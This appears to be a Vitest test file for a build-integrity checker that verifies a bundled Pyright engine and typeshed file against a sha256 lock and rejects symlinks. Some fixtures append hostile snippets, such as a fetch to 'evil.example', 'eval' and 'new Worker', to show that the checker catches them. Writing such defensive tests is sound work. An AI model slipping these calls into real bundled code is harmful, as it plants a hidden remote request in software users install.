import { createHash } from "node:crypto";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { afterEach, describe, expect, it } from "vitest";
import { listBuildEntries } from "../../scripts/buildEntries.ts";
import { copyPyEngine } from "../../scripts/copyPyEngine.ts";
import { pyBuildProblems } from "../../scripts/pyBuildChecks.ts";
import { ENGINE_FILE, type EngineLock, TYPESHED_FILE, verifyPyEngine } from "../../scripts/pyEngine.ts";
import { PY_ENGINE_FILES, PY_WORKER_FILE } from "../indexer/py/pyWorkerFiles.ts";
import { buildEntryProblems } from "./manifest-lint.ts";

// Fixture builds on disk: a built extension directory holding a clean pyWorker.js and an engine under pyright/, judged by the same
// pyBuildProblems call check-built makes, with a lock derived from the fixture bytes (so only the mutation under test can fail).
const sha = (s: string | Buffer): string => createHash("sha256").update(s).digest("hex");
const WORKER =
  '(function(){"use strict";importScripts("/pyright/codebaxEngine.js","/pyright/typeshed-stdlib.js");})();';
const CLEAN_ENGINE = "self.codebaxEngine={analyze:function(e){return e}};\n";
const CLEAN_TYPESHED = 'self.codebaxTypeshedStdlib = {"VERSIONS":"a: 3.0-"};\n';

const dirs: string[] = [];
afterEach(() => {
  for (const d of dirs.splice(0)) fs.rmSync(d, { recursive: true, force: true });
});
const tmp = (): string => {
  const d = fs.mkdtempSync(path.join(os.tmpdir(), "py-build-"));
  dirs.push(d);
  return d;
};

function lockFor(engine: string, typeshed: string): EngineLock {
  return {
    version: 1,
    pyright: { version: "1.1.415", commit: "1205312ab1ac970ac49b5e0f0cb1967a3e720e5e" },
    build: { pnpm: "11.21.0", lockfileSha256: "0".repeat(64) },
    overlaySources: {},
    files: {
      [ENGINE_FILE]: { sha256: sha(engine), bytes: Buffer.byteLength(engine) },
      [TYPESHED_FILE]: { sha256: sha(typeshed), bytes: Buffer.byteLength(typeshed) },
    },
    reviewedFindings: [],
  };
}

/** Writes a fixture build; `engine` / `typeshed` of null leave the file out. Returns the build dir. */
function build(engine: string | null, typeshed: string | null = CLEAN_TYPESHED): string {
  const out = tmp();
  fs.writeFileSync(path.join(out, "manifest.json"), "{}");
  fs.writeFileSync(path.join(out, PY_WORKER_FILE), WORKER);
  fs.mkdirSync(path.join(out, "pyright"));
  if (engine !== null) fs.writeFileSync(path.join(out, PY_ENGINE_FILES[0]), engine);
  if (typeshed !== null) fs.writeFileSync(path.join(out, PY_ENGINE_FILES[1]), typeshed);
  return out;
}
const list = (out: string): string[] =>
  fs
    .readdirSync(out, { recursive: true, withFileTypes: true })
    .filter((d) => d.isFile())
    .map((d) => path.relative(out, path.join(d.parentPath, d.name)).split(path.sep).join("/"));

function judge(out: string, lock: EngineLock, require = false) {
  const lines: string[] = [];
  const errors = pyBuildProblems(
    list(out),
    (rel) => fs.readFileSync(path.join(out, rel), "utf8"),
    (l) => lines.push(l),
    { verify: () => verifyPyEngine(path.join(out, "pyright"), lock), require },
  );
  return { errors, log: lines.join("\n") };
}

describe("pyBuildProblems with the engine in a fixture build", () => {
  it("passes a clean engine and typeshed that equal the lock, reporting INCLUDED", () => {
    const r = judge(build(CLEAN_ENGINE), lockFor(CLEAN_ENGINE, CLEAN_TYPESHED));
    expect(r.errors).toEqual([]);
    expect(r.log).toContain("py engine: INCLUDED");
  });
  it("fails when one byte of the engine differs from the lock (same size)", () => {
    const lock = lockFor(CLEAN_ENGINE, CLEAN_TYPESHED);
    const mutated = CLEAN_ENGINE.replace("analyze", "analyzf");
    const r = judge(build(mutated), lock);
    expect(r.errors.join("\n")).toContain("sha256");
    expect(r.errors.join("\n")).not.toContain("bytes !=");
  });
  it("fails when the locked sha256 is mutated", () => {
    const lock = lockFor(CLEAN_ENGINE, CLEAN_TYPESHED);
    lock.files[ENGINE_FILE].sha256 = "f".repeat(64);
    expect(judge(build(CLEAN_ENGINE), lock).errors.join("\n")).toContain("sha256");
  });
  it("fails when the typeshed bytes differ from the lock", () => {
    const lock = lockFor(CLEAN_ENGINE, CLEAN_TYPESHED);
    const r = judge(build(CLEAN_ENGINE, CLEAN_TYPESHED.replace("a: 3.0-", "a: 3.1-")), lock);
    expect(r.errors.join("\n")).toContain(TYPESHED_FILE);
  });
  it("fails on a wrong locked size", () => {
    const lock = lockFor(CLEAN_ENGINE, CLEAN_TYPESHED);
    lock.files[ENGINE_FILE].bytes += 1;
    expect(judge(build(CLEAN_ENGINE), lock).errors.join("\n")).toContain("bytes != locked");
  });
  it.each([
    ["fetch", 'fetch("https://evil.example/x");'],
    ["Worker", 'new Worker("x");'],
    ["eval", 'eval("1");'],
  ])("fails a hostile engine using %s even when the lock was rebuilt for its exact bytes", (_n, code) => {
    const hostile = `${CLEAN_ENGINE}${code}\n`;
    const r = judge(build(hostile), lockFor(hostile, CLEAN_TYPESHED));
    expect(r.errors.length).toBeGreaterThan(0);
    expect(r.errors.join("\n")).toContain("py engine:");
  });
  it("fails an unlocked finding (hash matches the lock, the finding multiset does not)", () => {
    const withFinding = `${CLEAN_ENGINE}var r=/[\\u0041]/;\n`;
    const r = judge(build(withFinding), lockFor(withFinding, CLEAN_TYPESHED));
    expect(r.errors.join("\n")).toContain("observed 1, locked 0");
  });
  it("refuses an engine when no verifier is supplied (fail closed)", () => {
    const out = build(CLEAN_ENGINE);
    const errors = pyBuildProblems(
      list(out),
      (rel) => fs.readFileSync(path.join(out, rel), "utf8"),
      () => {},
    );
    expect(errors.join("\n")).toContain("refusing INCLUDED");
  });
  it("reports an absent engine as NOT_INCLUDED, not a PASS, with no error", () => {
    const out = tmp();
    fs.writeFileSync(path.join(out, PY_WORKER_FILE), WORKER);
    const r = judge(out, lockFor(CLEAN_ENGINE, CLEAN_TYPESHED));
    expect(r.errors).toEqual([]);
    expect(r.log).toContain("NOT_INCLUDED");
    expect(r.log).toContain("not a PASS");
  });
  it("fails an absent engine when CODEBAX_REQUIRE_PY_ENGINE demands it", () => {
    const out = tmp();
    fs.writeFileSync(path.join(out, PY_WORKER_FILE), WORKER);
    const r = judge(out, lockFor(CLEAN_ENGINE, CLEAN_TYPESHED), true);
    expect(r.errors.join("\n")).toContain("CODEBAX_REQUIRE_PY_ENGINE=1");
  });
  it.each([
    ["fetch call", 'self.codebaxTypeshedStdlib = {"a":"b"};fetch("https://evil.example/x");\n'],
    ["not a data assignment", "self.codebaxTypeshedStdlib = {};self.x=1;\n"],
  ])("fails a hostile typeshed (%s) even when the lock was rebuilt for its bytes", (_n, typeshed) => {
    const r = judge(build(CLEAN_ENGINE, typeshed), lockFor(CLEAN_ENGINE, typeshed));
    expect(r.errors.join("\n")).toContain(TYPESHED_FILE);
  });
  it("reports a symlinked pyright/ directory in the build entries", () => {
    const out = tmp();
    const real = tmp();
    fs.symlinkSync(real, path.join(out, "pyright"));
    expect(buildEntryProblems(listBuildEntries(out)).join("\n")).toContain("symlink: pyright");
  });
  it("fails when only one engine file is present", () => {
    const r = judge(build(CLEAN_ENGINE, null), lockFor(CLEAN_ENGINE, CLEAN_TYPESHED));
    expect(r.errors.join("\n")).toContain("exactly one of");
  });
});

describe("check-built wiring (the coupling of coverage and content check)", () => {
  const text = fs.readFileSync(new URL("../../scripts/check-built.ts", import.meta.url), "utf8");
  const call = text.slice(text.indexOf("...pyBuildProblems("));
  it("passes pyBuildProblems a verifier of the built pyright/ directory against the lock, and the require flag", () => {
    expect(call).toMatch(/verify:\s*\(\)\s*=>\s*verifyPyEngine\(\s*path\.join\(outDir, "pyright"\)/);
    expect(call).toContain("py-engine.lock.json");
    expect(call).toContain("CODEBAX_REQUIRE_PY_ENGINE");
    expect(call).toMatch(/require:/);
  });
  it("runs both uncoveredScriptFiles (which covers the engine names) and pyBuildProblems", () => {
    expect(text).toContain("...uncoveredScriptFiles(");
    expect(text).toContain("...pyBuildProblems(");
  });
});

describe("copyPyEngine (the build step)", () => {
  const source = (): string => {
    const d = tmp();
    fs.writeFileSync(path.join(d, ENGINE_FILE), CLEAN_ENGINE);
    fs.writeFileSync(path.join(d, TYPESHED_FILE), CLEAN_TYPESHED);
    return d;
  };
  it("copies both files into pyright/ when CODEBAX_PY_ENGINE_DIR is set", () => {
    const out = tmp();
    const r = copyPyEngine({ CODEBAX_PY_ENGINE_DIR: source() }, out);
    expect(r.ok).toBe(true);
    expect(fs.readFileSync(path.join(out, PY_ENGINE_FILES[0]), "utf8")).toBe(CLEAN_ENGINE);
    expect(fs.readFileSync(path.join(out, PY_ENGINE_FILES[1]), "utf8")).toBe(CLEAN_TYPESHED);
  });
  it("copies nothing and reports NOT_INCLUDED when the variable is unset", () => {
    const out = tmp();
    const r = copyPyEngine({}, out);
    expect(r.ok).toBe(true);
    expect(r.lines.join("\n")).toContain("NOT_INCLUDED");
    expect(fs.existsSync(path.join(out, "pyright"))).toBe(false);
  });
  it("fails when the engine is required and the variable is unset", () => {
    expect(copyPyEngine({ CODEBAX_REQUIRE_PY_ENGINE: "1" }, tmp()).ok).toBe(false);
  });
  it("fails when a source file is missing, copying nothing", () => {
    const src = source();
    fs.rmSync(path.join(src, TYPESHED_FILE));
    const out = tmp();
    expect(copyPyEngine({ CODEBAX_PY_ENGINE_DIR: src }, out).ok).toBe(false);
    expect(fs.existsSync(path.join(out, "pyright"))).toBe(false);
  });
  it("fails when a source file is a symlink", () => {
    const src = source();
    const target = path.join(tmp(), "real.js");
    fs.writeFileSync(target, CLEAN_ENGINE);
    fs.rmSync(path.join(src, ENGINE_FILE));
    fs.symlinkSync(target, path.join(src, ENGINE_FILE));
    expect(copyPyEngine({ CODEBAX_PY_ENGINE_DIR: src }, tmp()).ok).toBe(false);
  });
  it("fails when the destination pyright/ is a symlink", () => {
    const out = tmp();
    fs.symlinkSync(tmp(), path.join(out, "pyright"));
    expect(copyPyEngine({ CODEBAX_PY_ENGINE_DIR: source() }, out).ok).toBe(false);
  });
  it("fails when a destination file is a symlink", () => {
    const out = tmp();
    fs.mkdirSync(path.join(out, "pyright"));
    fs.symlinkSync(path.join(tmp(), "x.js"), path.join(out, PY_ENGINE_FILES[0]));
    expect(copyPyEngine({ CODEBAX_PY_ENGINE_DIR: source() }, out).ok).toBe(false);
  });
});
